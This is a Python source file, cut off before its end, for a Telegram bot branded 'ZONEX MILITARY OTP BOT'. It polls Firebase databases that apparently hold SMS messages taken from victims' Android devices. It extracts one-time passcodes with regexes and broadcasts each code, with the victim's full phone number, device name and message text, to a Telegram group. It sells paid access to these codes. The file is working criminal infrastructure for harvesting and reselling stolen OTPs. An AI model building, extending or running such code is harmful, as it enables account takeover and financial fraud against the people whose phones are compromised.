

#!/usr/bin/env python3
"""
╔══════════════════════════════════════════╗
║     ZONEX MILITARY OTP BOT v9.1          ║
║  FIX: Only Real OTP Alerts + Full Phone  ║
║  + Device Name + No Duplicate Numbers    ║
╚══════════════════════════════════════════╝
"""

import os, re, json, logging, string, random, asyncio, hashlib, html
from datetime import datetime, timedelta, timezone
from typing import Optional
import aiohttp
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, ChatMember
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    ContextTypes, MessageHandler, filters, ConversationHandler
)
from telegram.error import TelegramError

# ─── Config ───────────────────────────────────────────────────────────────────
BOT_TOKEN      = os.getenv("BOT_TOKEN", "")
_admin_ids_setting = (
    os.getenv("ADMIN_IDS")
    or os.getenv("ADMIN_ID")
    or os.getenv("ADMIN")
    or "8917259924"
)
ADMIN_IDS      = [int(x.strip()) for x in _admin_ids_setting.split(",") if x.strip()]
ADMIN_USERNAME = "@AG14447"
BOT_DEV        = "@ZonexXearningBot"
DATA_FILE      = "bot/data.json"
AUTO_REFRESH   = 10
TARGET_GROUP_ID = -1004463422895 

# ─── Firebase Configuration ─────────────────────────────────────────────────
FIREBASE_CONFIG = {
    "apiKey": os.getenv("FIREBASE_API_KEY", ""),
    "authDomain": "era-ka-store.firebaseapp.com",
    "projectId": "era-ka-store",
    "storageBucket": "era-ka-store.firebasestorage.app",
    "messagingSenderId": "540743058625",
    "appId": "1:540743058625:web:d0938c9cfa3e4750e48040",
    "measurementId": "G-QZGN0SFYHC",
    "databaseURL": "https://era-ka-store-default-rtdb.firebaseio.com"
}

GAPI_KEY = FIREBASE_CONFIG["apiKey"]
FS_PROJECT = FIREBASE_CONFIG["projectId"]
FS_RTDB_URL = f"https://{FS_PROJECT}-default-rtdb.firebaseio.com/bot_data.json"

DEVICES_PER_PAGE = 6
WELCOME_HOURS  = 1

CHANNELS = ["zonexarmy", "SMARTEARNERS011", "ZonexotpGroup"]
CH_NAMES = {
    "zonexarmy": "𝐙𝐎𝐍𝐄𝐗 𝐀𝐫𝐞𝐚 💸💸",
    "SMARTEARNERS011": "SMART EARNERS",
    "ZonexotpGroup": "𝐙𝐎𝐍𝐄𝐗 𝐎𝐓𝐏 𝐆𝐫𝐨𝐮𝐩 🛡️",
}

# ─── Conversation states ──────────────────────────────────────────────────────
WAIT_KEY        = 10
WAIT_FB_URL     = 20
WAIT_FB_LABEL   = 21
WAIT_BROADCAST  = 30
WAIT_PLAN_TIME  = 40
WAIT_PLAN_PRICE = 41
WAIT_ADD_TIME   = 50

logging.basicConfig(format="%(asctime)s | %(levelname)s | %(message)s",
                    level=logging.INFO, datefmt="%Y-%m-%d %H:%M:%S")
logger = logging.getLogger(__name__)

_refresh_lock: asyncio.Lock = None
processed_sms_hashes = set() 

def _gen_key_raw(length=10) -> str:
    return "ZONEX-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=length))

# ─── Persistent Storage ───────────────────────────────────────────────────────
def _default_data() -> dict:
    return {
        "users": {},
        "firebase_configs": [
            {"url": "https://paisa-8e4f4-default-rtdb.firebaseio.com",
             "label": "Main DB", "key": ""}
        ],
        "pricing_plans": [
            {"id": "p1", "hours": 24,  "price": 30,  "label": "1 Din (24h)"},
            {"id": "p2", "hours": 168, "price": 100, "label": "7 Din (168h)"},
            {"id": "p3", "hours": 720, "price": 500, "label": "30 Din (720h)"},
        ],
        "referral_hours": 1,
        "upi_id": "",
        "qr_file_id": "",
        "pending_payments": {},
        "maintenance": False,
        "group_alerts_enabled": True,
    }

def _migrate_keys(d: dict) -> dict:
    for uid, u in d.get("users", {}).items():
        k = u.get("key", "")
        if not k.startswith("ZONEX-"):
            u["key"] = _gen_key_raw()
    return d

def load_data() -> dict:
    try:
        if os.path.exists(DATA_FILE):
            with open(DATA_FILE) as f:
                d = json.load(f)
            d.pop("activation_codes", None)
            d = _migrate_keys(d)
            
            for uid, u in d.get("users", {}).items():
                u.setdefault("expires_at",     None)
                u.setdefault("referred_by",    None)
                u.setdefault("referral_count", 0)
                u.setdefault("channels_done",  False)
                u.setdefault("key_verified",   False)
                u.setdefault("banned",         False)
            d.setdefault("pricing_plans", _default_data()["pricing_plans"])
            d.setdefault("referral_hours", 1)
            d.setdefault("upi_id", "")
            d.setdefault("qr_file_id", "")
            d.setdefault("pending_payments", {})
            d.setdefault("maintenance", False)
            d.setdefault("group_alerts_enabled", True)
            return d
    except Exception as e:
        logger.error(f"load_data: {e}")
    return _default_data()

def save_data(d: dict):
    os.makedirs(os.path.dirname(DATA_FILE), exist_ok=True)
    with open(DATA_FILE, "w") as f:
        json.dump(d, f, indent=2)
    try:
        loop = asyncio.get_running_loop()
        loop.create_task(_push_firestore(d))
    except RuntimeError:
        pass

async def _push_firestore(d: dict):
    if not GAPI_KEY: return
    try:
        payload = json.dumps(d, separators=(",", ":"))
        url = f"{FS_RTDB_URL}?auth={GAPI_KEY}"
        async with _get_session().put(url, data=payload, headers={"Content-Type": "application/json"}) as r:
            pass
    except Exception as e:
        logger.warning(f"❌ Firebase RTDB push error: {e}")

async def _load_firestore() -> bool:
    if not GAPI_KEY: return False
    try:
        url = f"{FS_RTDB_URL}?auth={GAPI_KEY}"
        async with _get_session().get(url) as r:
            if r.status == 200:
                d = await r.json()
                if not isinstance(d, dict): return False
                d.pop("activation_codes", None)
                d = _migrate_keys(d)
                
                for uid, u in d.get("users", {}).items():
                    u.setdefault("expires_at",     None)
                    u.setdefault("referred_by",    None)
                    u.setdefault("referral_count", 0)
                    u.setdefault("channels_done",  False)
                    u.setdefault("key_verified",   False)
                    u.setdefault("banned",         False)
                d.setdefault("pricing_plans",    _default_data()["pricing_plans"])
                d.setdefault("referral_hours",   1)
                d.setdefault("upi_id",           "")
                d.setdefault("qr_file_id",       "")
                d.setdefault("pending_payments", {})
                d.setdefault("maintenance",      False)
                d.setdefault("group_alerts_enabled", True)
                global data
                data = d
                os.makedirs(os.path.dirname(DATA_FILE), exist_ok=True)
                with open(DATA_FILE, "w") as f:
                    json.dump(d, f, indent=2)
                return True
    except Exception as e:
        logger.warning(f"Firebase load error: {e}")
    return False

data = load_data()

async def _sync_from_firebase_on_startup():
    loaded = await _load_firestore()
    if not loaded:
        logger.info("⚠️ Using local data.json")

# ─── Cache ────────────────────────────────────────────────────────────────────
device_cache: dict   = {}
otp_cache:    dict   = {}
last_refresh         = "Never"
fb_last_sync: dict   = {}
fb_conn_status: dict = {}

_http_session: Optional[aiohttp.ClientSession] = None

def _get_session() -> aiohttp.ClientSession:
    global _http_session
    if _http_session is None or _http_session.closed:
        connector = aiohttp.TCPConnector(limit=30, ttl_dns_cache=300, enable_cleanup_closed=True)
        _http_session = aiohttp.ClientSession(
            connector=connector,
            timeout=aiohttp.ClientTimeout(total=10),
        )
    return _http_session

IST = timezone(timedelta(hours=5, minutes=30))

def now_dt() -> datetime: return datetime.now(IST).replace(tzinfo=None)
def now_str() -> str: return now_dt().strftime("%Y-%m-%d %H:%M:%S")

def expires_dt(uid: int) -> Optional[datetime]:
    s = data["users"].get(str(uid), {}).get("expires_at")
    if not s: return None
    try: return datetime.strptime(s, "%Y-%m-%d %H:%M:%S")
    except: return None

def time_left_str(uid: int) -> str:
    if is_admin(uid): return "∞ Unlimited"
    exp = expires_dt(uid)
    if not exp: return "❌ No Access"
    diff = exp - now_dt()
    if diff.total_seconds() <= 0: return "⏰ Expired"
    h = int(diff.total_seconds() // 3600)
    m = int((diff.total_seconds() % 3600) // 60)
    if h >= 24: return f"✅ {h//24}d {h%24}h {m}m"
    return f"✅ {h}h {m}m"

def time_left_detailed(uid: int) -> str:
    if is_admin(uid): return "∞ Unlimited"
    exp = expires_dt(uid)
    if not exp: return "❌ No Access"
    diff = exp - now_dt()
    if diff.total_seconds() <= 0: return f"⏰ Expired ({exp.strftime('%d/%m %H:%M')})"
    h = int(diff.total_seconds() // 3600)
    m = int((diff.total_seconds() % 3600) // 60)
    exp_str = exp.strftime('%d/%m/%Y %H:%M')
    if h >= 24: return f"✅ {h//24}d {h%24}h {m}m left\n   📅 Expires: {exp_str}"
    return f"✅ {h}h {m}m left\n   📅 Expires: {exp_str}"

def add_hours(uid: int, hours: float):
    exp = expires_dt(uid)
    base = now_dt() if (not exp or exp < now_dt()) else exp
    new_exp = base + timedelta(hours=hours)
    if new_exp < now_dt() and hours < 0: new_exp = now_dt() - timedelta(seconds=1)
    data["users"][str(uid)]["expires_at"] = new_exp.strftime("%Y-%m-%d %H:%M:%S")
    save_data(data)

def is_admin(uid: int) -> bool: return uid in ADMIN_IDS
def is_banned(uid: int) -> bool: return bool(data["users"].get(str(uid), {}).get("banned", False))
def has_access(uid: int) -> bool:
    if is_admin(uid): return True
    if is_banned(uid): return False
    exp = expires_dt(uid)
    return bool(exp and exp > now_dt())

def ensure_user(uid: int, username: str, name: str, referred_by: Optional[int] = None) -> dict:
    uid_s = str(uid)
    if uid_s not in data["users"]:
        key = _gen_key_raw()
        while any(u.get("key") == key for u in data["users"].values()): key = _gen_key_raw()
        data["users"][uid_s] = {
            "username": username or "", "name": name or "",
            "joined": now_str(), "key": key,
            "expires_at": None, "referred_by": referred_by,
            "referral_count": 0, "channels_done": False,
            "key_verified": False, "banned": False,
        }
        save_data(data)
    return data["users"][uid_s]

def get_key(uid: int) -> str: return data["users"].get(str(uid), {}).get("key", "—")

async def check_channels(bot, uid: int) -> tuple[bool, list[str]]:
    missing = []
    for ch in CHANNELS:
        try:
            m = await bot.get_chat_member(f"@{ch}", uid)
            if m.status in (ChatMember.LEFT, ChatMember.BANNED): missing.append(ch)
        except TelegramError: pass
    return len(missing) == 0, missing

def kb_channels(missing: list[str]) -> InlineKeyboardMarkup:
    rows = [[InlineKeyboardButton(CH_NAMES.get(ch, f"@{ch}"), url=f"https://t.me/{ch}")] for ch in missing]
    rows.append([InlineKeyboardButton("✅ Continue Verify", callback_data="check_join")])
    return InlineKeyboardMarkup(rows)

# ══════════════════════════════════════════════════════════════════════════════
#  ★★★ FIXED LAYOUT: OTP TOP, MASKED PHONE, MESSAGE BOTTOM ★★★
# ══════════════════════════════════════════════════════════════════════════════

def get_country_str(phone: str) -> str:
    if not phone or phone == "—": return "Unknown 🌐"
    clean = re.sub(r'\D', '', phone)
    if phone.startswith("+91") or (len(clean) == 10 and clean[0] in '6789'):
        return "India 🇮🇳"
    elif phone.startswith("+92"): return "Pakistan 🇵🇰"
    elif phone.startswith("+880"): return "Bangladesh 🇧🇩"
    elif phone.startswith("+977"): return "Nepal 🇳🇵"
    elif phone.startswith("+94"): return "Sri Lanka 🇱🇰"
    return "Unknown 🌐"

def mask_phone(phone: str) -> str:
    if not phone or phone == "—": return "—"
    clean = re.sub(r'\D', '', phone)
    if len(clean) >= 10:
        country = "+91 " if (phone.startswith("+91") or len(clean)==10) else "+"
        start = clean[:4]
        end = clean[-4:]
        return f"{country}{start}..{end}" 
    return "—"

def _normalize_phone(ph) -> str:
    if ph is None: return "—"
    s = str(ph).strip()
    bad_words = {"unknown", "none", "null", "n/a", "na", "no number", "no phone", "not available", "unavailable", "undefined", "invalid", "not found", "—", "-", "–", "", "0", "00"}
    if not s or s.lower() in bad_words: return "—"
    
    digits = re.sub(r"[^\d+]", "", s)
    if not digits or digits in ("+", ""): return "—"
    pure = digits.lstrip("+")
    if not pure.isdigit(): return "—"
    if len(pure) == 10 and pure[0] in "6789": return f"+91{pure}"
    if len(pure) == 12 and pure.startswith("91"): return f"+{pure}"
    if len(pure) >= 10: return f"+{pure}"
    return "—"

def _extract_phone(info: dict) -> str:
    if not isinstance(info, dict): return "—"
    
    # 1) Poori JSON string se Indian number dhoondo (sabse strong)
    try:
        json_str = json.dumps(info, default=str)
        matches = re.findall(r'(?:\+?91[\s\-]?)?([6-9]\d{9})\b', json_str)
        if matches:
            return _normalize_phone(matches[0])
    except Exception:
        pass
    
    keys = (
        "mobNo", "phoneNumber", "phone", "mobile", "Mobile",
        "phone_number", "PhoneNumber", "contact", "number", "msisdn",
        "sim1", "sim2", "number1", "number2", "phone1", "phone2", "Sim1", "Sim2"
    )
    
    # 2) Top-level keys
    for k in keys:
        v = info.get(k)
        if v is not None and str(v).strip():
            n = _normalize_phone(v)
            if n != "—": return n
            
    # 3) sims array / dict
    sims = info.get("sims") or info.get("Sim") or info.get("SIM") or {}
    sim_list = sims if isinstance(sims, list) else list(sims.values()) if isinstance(sims, dict) else []
    for sim in sim_list:
        if not isinstance(sim, dict): continue
        for k in keys:
            v = sim.get(k)
            if v is not None and str(v).strip():
                n = _normalize_phone(v)
                if n != "—": return n
    
    # 4) Nested dicts
    for k, v in info.items():
        if isinstance(v, dict):
            for kk in keys:
                val = v.get(kk)
                if val is not None and str(val).strip():
                    n = _normalize_phone(val)
                    if n != "—": return n
    return "—"

def _is_online_fb(info: dict) -> bool:
    if not isinstance(info, dict): return False
    for k in ("status", "isOnline", "is_online", "online", "isActive", "active"):
        v = info.get(k)
        if v is None: continue
        if isinstance(v, bool): return v
        s = str(v).strip().lower()
        if s in ("true", "1", "online", "yes", "on", "active"): return True
        if s in ("false", "0", "offline", "no", "off", "inactive", ""): return False
    return False

def _build_device_record(info: dict, dev_id: str) -> dict:
    if not isinstance(info, dict): info = {}
    phone = _extract_phone(info)
    phone_ok = phone != "—"
    fb_online = _is_online_fb(info)
    is_online = bool(fb_online)
    # FIX: phone na ho to bhi online dikhao
    display_online = is_online
    
    ts_raw = (info.get("lastSeen") or info.get("last_seen") or info.get("lastOnline") or info.get("last_online") or "")
    return {
        "online":    display_online,
        "has_phone": phone_ok,
        "phone":     phone, 
        "name":      str(info.get("modelName") or info.get("model") or info.get("name") or dev_id),
        "battery":   str(info.get("battery", "—")),
        "android":   str(info.get("androidV") or info.get("androidVersion") or info.get("version", "—")),
        "network":   str(info.get("service_provider") or info.get("provider") or info.get("carrier", "—")),
        "ip":        str(info.get("ip_address") or info.get("ip", "—")),
        "last_seen": fmt_ts(ts_raw),
        "raw_id":    dev_id,
    }

# ══════════════════════════════════════════════════════════════════════════════
#  ★★★ ALERTS & FETCH ★★★
# ══════════════════════════════════════════════════════════════════════════════

async def fb_get(url: str, path: str, key: str = "") -> Optional[dict]:
    base = url.rstrip("/")
    ep   = f"{base}/{path}.json" + (f"?auth={key}" if key else "")
    try:
        async with _get_session().get(ep) as r:
            if r.status == 200: return await r.json()
            return None
    except Exception as e:
        logger.warning(f"fb_get [{path}]: {e}")
    return None

async def send_group_alert(bot, info: dict, msg_data: dict):
    if not data.get("group_alerts_enabled", True): return
    
    phone = info.get('phone', '—') or "—"
    country_str = get_country_str(phone)
    # Full phone dikhao agar milta hai, warna masked
    display_phone = phone if phone != "—" else "—"
    masked_phone = mask_phone(phone)
    device_name = info.get('name', '—') or "—"
    
    otp_val = msg_data.get('otp') or "Not Found"
    # Safety: None ya empty string ko "Not Found" bana do
    if otp_val in (None, "None", ""):
        otp_val = "Not Found"
    
    msg_text = msg_data.get('msg', '') or ""
    sender = msg_data.get('sender', 'Unknown') or "Unknown"
    time_str = msg_data.get('time', '—') or "—"
    
    # Custom Layout
    alert_text = (
        "⚡ <b>𝐎𝐓𝐏 𝐆𝐑𝐎𝐔𝐏 𝐀𝐋𝐄𝐑𝐓</b> ⚡\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "—\n\n"
        "🔐 <b>𝐕𝐄𝐑𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 𝐂𝐎𝐃𝐄</b>\n\n"
        f"\"<b>{otp_val}</b>\"\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "—\n\n"
        f"📱 <b>𝐏𝐇𝐎𝐍𝐄 𝐍𝐔𝐌𝐁𝐄𝐑</b>\n<code>{display_phone}</code>\n\n"
        f"🏷 <b>𝐃𝐄𝐕𝐈𝐂𝐄</b>\n{html.escape(str(device_name))}\n\n"
        f"🌍 <b>𝐂𝐎𝐔𝐍𝐓𝐑𝐘</b>\n{country_str}\n\n"
        f"👤 <b>𝐒𝐄𝐍𝐃𝐄𝐑 / 𝐀𝐏𝐏</b>\n{html.escape(str(sender))}\n\n"
        f"🕒 <b>𝐓𝐈𝐌𝐄</b>\n{time_str}\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "—\n\n"
        f"💬 <b>𝐌𝐄𝐒𝐒𝐀𝐆𝐄</b>\n{html.escape(msg_text)}\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "—\n\n"
        f"🤖 {BOT_DEV}\n"
        "⚡ <b>𝐏𝐎𝐖𝐄𝐑𝐄𝐃 𝐁𝐘 𝐙𝐎𝐍𝐄𝐗 𝐗</b>"
    )
    try:
        await bot.send_message(chat_id=TARGET_GROUP_ID, text=alert_text, parse_mode="HTML", disable_web_page_preview=True)
        logger.info(f"🚀 Group Alert Sent: {display_phone} | OTP: {otp_val}")
    except Exception as e:
        logger.error(f"❌ Group Alert Failed: {e}")

async def fetch_otps(url: str, key: str, dev_id: str):
    raw = await fb_get(url, f"messages/{dev_id}", key)
    if raw is None: raw = await fb_get(url, f"clients/{dev_id}/messages", key)
    if not isinstance(raw, dict): return [], None, []

    otps, all_msgs = [], []
    last_any_dt = None

    for msg in reversed(list(raw.values())[-50:]):
        if not isinstance(msg, dict): continue
        
        body   = str(msg.get("message") or msg.get("body") or msg.get("text") or msg.get("msg") or msg.get("content") or "")
        sender = str(msg.get("sender") or msg.get("from") or msg.get("address") or msg.get("originatingAddress") or msg.get("originator") or "Unknown")
        ts     = msg.get("dateTime") or msg.get("date") or msg.get("timestamp") or msg.get("time") or ""
        msg_dt = _parse_ts_dt(ts)
        
        if msg_dt and (last_any_dt is None or msg_dt > last_any_dt):
            last_any_dt = msg_dt
        
        otp = extract_otp(body)
        msg_obj = {
            "otp": otp, "sender": sender,
            "time": fmt_ts(ts), "msg": body[:300], "_dt": msg_dt,
        }
        
        if otp: otps.append(msg_obj)
        all_msgs.append(msg_obj)
        
    return otps, last_any_dt, all_msgs

async def refresh_firebase(cfg: dict, bot):
    url, key, label = cfg["url"], cfg.get("key", ""), cfg["label"]
    clients = await fb_get(url, "clients", key)
    if not isinstance(clients, dict):
        fb_conn_status[label] = "error"
        return

    valid = [(d, i) for d, i in clients.items() if isinstance(i, dict)]
    
    async def _fetch_one(dev_id):
        try: return await fetch_otps(url, key, dev_id)
        except Exception as e: return [], None, []

    results = await asyncio.gather(*[_fetch_one(dev_id) for dev_id, _ in valid])

    devs, otps_map = {}, {}
    for (dev_id, info), (raw_otps, _last_msg_dt, all_msgs) in zip(valid, results):
        record = _build_device_record(info, dev_id)
        devs[dev_id] = record
        
        valid_otps = []
        for m in raw_otps:
            if m["_dt"] and (now_dt() - m["_dt"]).total_seconds() < 900:
                valid_otps.append(m)
        otps_map[dev_id] = valid_otps[:10]

        for msg in all_msgs:
            is_recent = msg["_dt"] and (now_dt() - msg["_dt"]).total_seconds() < 300
            # FIX: Sirf tab alert bhejo jab real OTP mila ho (None wale skip)
            if is_recent and msg.get("otp"):
                msg_hash = hashlib.md5(f"{dev_id}_{msg['time']}_{msg['sender']}_{msg['msg'][:20]}".encode()).hexdigest()
                if msg_hash not in processed_sms_hashes:
                    processed_sms_hashes.add(msg_hash)
                    await send_group_alert(bot, record, msg)

    device_cache[label]   = devs
    otp_cache[label]      = otps_map
    fb_last_sync[label]   = now_dt().strftime("%H:%M:%S")
    fb_conn_status[label] = "ok"

async def refresh_clients_only(cfg: dict):
    url, key, label = cfg["url"], cfg.get("key", ""), cfg["label"]
    clients = await fb_get(url, "clients", key)
    if not isinstance(clients, dict):
        fb_conn_status[label] = "error"
        return
    devs = {}
    for dev_id, info in clients.items():
        if not isinstance(info, dict): continue
        devs[dev_id] = _build_device_record(info, dev_id)
    device_cache[label]   = devs
    fb_last_sync[label]   = now_dt().strftime("%H:%M:%S")
    fb_conn_status[label] = "ok"

async def refresh_all(bot=None):
    global last_refresh, _refresh_lock
    if _refresh_lock is None: _refresh_lock = asyncio.Lock()
    if _refresh_lock.locked():
        async with _refresh_lock: return
    async with _refresh_lock:
        async def _safe(cfg):
            try: await refresh_firebase(cfg, bot)
            except Exception as e:
                logger.error(f"Refresh [{cfg['label']}]: {e}")
                fb_conn_status[cfg["label"]] = "error"
        await asyncio.gather(*[_safe(cfg) for cfg in data["firebase_configs"]])
        last_refresh = now_dt().strftime("%H:%M:%S")
        if len(processed_sms_hashes) > 5000: processed_sms_hashes.clear()
        logger.info(f"✅ Refresh done | {last_refresh}")

# ─── Counters ────────────────────────────────────────────────────────────────
def count_online() -> int:
    return sum(1 for dm in device_cache.values() for d in dm.values() if d.get("online"))

def count_total() -> int:
    return sum(len(dm) for dm in device_cache.values())

def count_otps() -> int:
    return sum(len(ol) for om in otp_cache.values() for ol in om.values())

def all_online() -> list:
    """Online devices with duplicate phones removed (same number only once)."""
    seen_phones = set()
    result = []
    # Collect all online first
    raw = [
        (lb, did, info)
        for lb, dm in device_cache.items()
        for did, info in dm.items()
        if info.get("online")
    ]
    # Sort: phones first, then by phone number
    raw.sort(key=lambda x: (0 if (x[2].get("phone") or "—") != "—" else 1, str(x[2].get("phone") or ""), x[1]))
    
    for lb, did, info in raw:
        ph = info.get("phone") or "—"
        if ph != "—":
            # Normalize for comparison (last 10 digits)
            key = re.sub(r"\D", "", ph)[-10:]
            if key in seen_phones:
                continue
            seen_phones.add(key)
        else:
            # No phone → unique by device id
            key = f"{lb}:{did}"
            if key in seen_phones:
                continue
            seen_phones.add(key)
        result.append((lb, did, info))
    return result

def resolve_label(esc: str) -> str:
    for cfg in data["firebase_configs"]:
        if cfg["label"].replace(":", "_") == esc or cfg["label"] == esc: return cfg["label"]
    return esc

# ─── OTP parsing ──────────────────────────────────────────────────────────────
def extract_otp(text: str) -> Optional[str]:
    pats = [
        r'(?:OTP|One[\s\-]?Time[\s\-]?Password)\s*(?:is|:|\s)\s*(\d{4,8})',
        r'(\d{4,8})\s+(?:is\s+)?(?:your|the)\s+(?:OTP|One[\s\-]?Time)',
        r'(?:verification\s+code|verify\s+code|auth\s+code|login\s+code)\s*[:\-]?\s*(\d{4,8})',
        r'(?:code|passcode|security\s+code|access\s+code)\s*[:\-]\s*(\d{4,8})',
        r'(?:your|the)\s+(?:OTP|code|PIN|passcode)\s+(?:is\s+)?(\d{4,8})',
        r'(?:PIN|pin)\s*[:\-]\s*(\d{4,8})',
        r'\b(\d{6})\s+(?:is\s+)?(?:your|the|this)\b',
        r'(?:is|:)\s+(\d{6})\b', r'(?:is|:)\s+(\d{4})\b', r'(?:is|:)\s+(\d{8})\b',
        r'(?:use|enter|share)\s+(?:this\s+)?(?:OTP|code)\s*[:\-]?\s*(\d{4,8})',
        r'(?:do not|dont|never)\s+share.*?(\d{6})',
        r'(?:do not|dont|never)\s+share.*?(\d{4})',
        r'valid\s+for.*?(\d{6})', r'expires?\s+in.*?(\d{6})',
    ]
    skip = {'2023','2024','2025','2026','2027','2028','2029','2030','1234','0000','1111','2222','3333','4444','5555','6666','7777','8888','9999','12345','123456','000000','111111'}
    
    for p in pats:
        m = re.search(p, text, re.IGNORECASE)
        if m and m.group(1) not in skip: return m.group(1)
        
    m = re.search(r'\b(\d{4,8})\b', text)
    if m and m.group(1) not in skip: return m.group(1)
    return None

def _parse_ts_dt(ts) -> Optional[datetime]:
    try:
        if isinstance(ts, (int, float)):
            t = int(ts)
            if t < 1e12: t *= 1000
            return datetime.utcfromtimestamp(t / 1000) + timedelta(hours=5, minutes=30)
        if isinstance(ts, str) and ts.strip():
            clean = ts.replace(" | ", " ").replace("|", " ").strip()
            for fmt in ("%Y-%m-%dT%H:%M:%S", "%d/%m/%Y %H:%M:%S", "%d-%m-%Y %H:%M:%S", "%d/%m/%Y, %H:%M:%S", "%d-%m-%Y %H:%M", "%d/%m/%Y %H:%M", "%Y-%m-%d %H:%M:%S", "%Y-%m-%d %H:%M"):
                try: return datetime.strptime(clean[:19], fmt)
                except: pass
    except: pass
    return None

def fmt_ts(ts) -> str:
    try:
        if isinstance(ts, (int, float)):
            t = int(ts)
            if t < 1e12: t *= 1000
            return (datetime.utcfromtimestamp(t/1000) + timedelta(hours=5, minutes=30)).strftime("%d/%m/%Y %H:%M")
        if isinstance(ts, str) and ts.strip():
            clean = ts.replace(" | ", " ").replace("|", " ").strip()
            for fmt in ("%Y-%m-%dT%H:%M:%S", "%d/%m/%Y %H:%M:%S", "%d-%m-%Y %H:%M:%S", "%d/%m/%Y, %H:%M:%S", "%d-%m-%Y %H:%M", "%d/%m/%Y %H:%M", "%Y-%m-%d %H:%M:%S", "%Y-%m-%d %H:%M"):
                try: return datetime.strptime(clean[:19], fmt).strftime("%d/%m/%Y %H:%M")
                except: pass
            return clean[:16]
    except: pass
    return "—"

# ─── Text Builders (UI) ─────────────────────────────────────────────────────
def txt_welcome_panel(name: str, uid: int) -> str:
    tl  = time_left_str(uid)
    on  = count_online()
    otp = count_otps()
    status = "✅ Active" if has_access(uid) else "❌ Expired"
    return (
        f"╭━━━━━━━━━━━━━━━━━━━━━━╮\n🤖 <b>𝐙𝐎𝐍𝐄𝐗 𝐗 𝐎𝐓𝐏 𝐁𝐎𝐓</b>\n╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
        f"👋 Welcome, <b>{name}</b>!\n\n"
        f"╭──────────────────────╮\n⏱️ <b>𝐀𝐂𝐂𝐄𝐒𝐒</b>  ›  {tl}\n🟢 <b>𝐒𝐓𝐀𝐓𝐔𝐒</b>   ›  {status}\n╰──────────────────────╯\n\n"
        f"╭━━━ 📡 <b>𝐋𝐈𝐕𝐄 𝐒𝐓𝐀𝐓𝐒</b> ━━━╮\n🟢 Online      › {on}\n🔑 Total OTPs  › {otp}\n╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
        f"🕐 Last Sync  › {last_refresh}\n🔄 Auto Refresh › {AUTO_REFRESH}s"
    )

def txt_device_card(label: str, dev_id: str) -> str:
    info  = device_cache.get(label, {}).get(dev_id, {})
    otps  = otp_cache.get(label, {}).get(dev_id, [])
    header = (
        f"╭━━━━━━━━━━━━━━━━━━━━━━╮\n📱 <b>𝐃𝐄𝐕𝐈𝐂𝐄 𝐈𝐍𝐅𝐎</b>\n╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
        f"╭──────────────────────╮\n"
        f"📞 Number   › <code>{info.get('phone','—')}</code>\n"
        f"🔋 Battery  › {info.get('battery','—')}\n"
        f"🤖 Android  › {info.get('android','—')}\n"
        f"📡 Network  › {info.get('network','—')}\n"
        f"🌐 IP       › {info.get('ip','—')}\n"
        f"🕐 Last Seen › {info.get('last_seen','—')}\n"
        f"🔥 Database › {label}\n"
        f"╰──────────────────────╯\n\n"
        f"╭━━━ 🔑 <b>𝐋𝐀𝐓𝐄𝐒𝐓 𝐎𝐓𝐏</b> ━━━╮\n"
    )
    lines = [header]
    if otps:
        e = otps[0]
        lines.append(f"⚡ CODE   › <b><code>{e['otp']}</code></b>\n📤 Sender › {e['sender']}\n🕐 Time   › {e['time']}\n╰━━━━━━━━━━━━━━━━━━━━━━╯")
    else:
        lines.append(f"❌ <i>Koi recent OTP nahi mila</i>\n╰━━━━━━━━━━━━━━━━━━━━━━╯")
    return "".join(lines)

def txt_otp_alert(label: str, dev_id: str, e: dict, info: dict) -> str:
    msg_text = e.get('msg', '')
    if len(msg_text) > 300: msg_text = msg_text[:300] + "..."
    
    phone = info.get('phone', '—')
    country_str = get_country_str(phone)
    
    return (
        "⚡ <b>𝐎𝐓𝐏 𝐀𝐋𝐄𝐑𝐓</b> ⚡\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "—\n\n"
        "🔐 <b>𝐕𝐄𝐑𝐈𝐅𝐈𝐂𝐀𝐓𝐈𝐎𝐍 𝐂𝐎𝐃𝐄</b>\n\n"
        f"\"<b>{e['otp']}</b>\"\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "—\n\n"
        f"📱 <b>𝐏𝐇𝐎𝐍𝐄 𝐍𝐔𝐌𝐁𝐄𝐑</b>\n<code>{phone}</code>\n\n"
        f"🌍 <b>𝐂𝐎𝐔𝐍𝐓𝐑𝐘</b>\n{country_str}\n\n"
        f"👤 <b>𝐒𝐄𝐍𝐃𝐄𝐑</b>\n{e['sender']}\n\n"
        f"🕒 <b>𝐓𝐈𝐌𝐄</b>\n{e['time']}\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "—\n\n"
        f"💬 <b>𝐌𝐄𝐒𝐒𝐀𝐆𝐄</b>\n{html.escape(msg_text)}\n\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        "—\n\n"
        f"🤖 {BOT_DEV}\n"
        "⚡ <b>𝐏𝐎𝐖𝐄𝐑𝐄𝐃 𝐁𝐘 𝐙𝐎𝐍𝐄𝐗 𝐗</b>"
    )

def txt_user_panel(uid: int) -> str:
    u    = data["users"].get(str(uid), {})
    key  = u.get("key","—")
    refs = u.get("referral_count", 0)
    rh   = get_referral_hours()
    tl   = time_left_detailed(uid)
    return (
        f"╭━━━━━━━━━━━━━━━━━━━━━━╮\n🔑 <b>𝐊𝐄𝐘 𝐒𝐘𝐒𝐓𝐄𝐌</b>\n╰━━━━━━━━━━━━━━━━━━━━━━╯\n\n"
        f"🆔 User ID\n   <code>{uid}</code>\n\n⏱ Access Status\n   <b>{tl}</b>\n\n"
        f"🗝 Permanent Key\n   <code>{key}</code>\n\n👥 Referrals  ›  <b>{refs}</b>  <i>(+{int(refs*rh)}h earned)</i>\n\n"
        f"<i>Key kabhi nahi badlegi — sirf tumhari hai 🔒</i>"
    )

def txt_stats() -> str:
    active = sum(1 for s, u in data["users"].items() if has_access(int(s)))
    return (
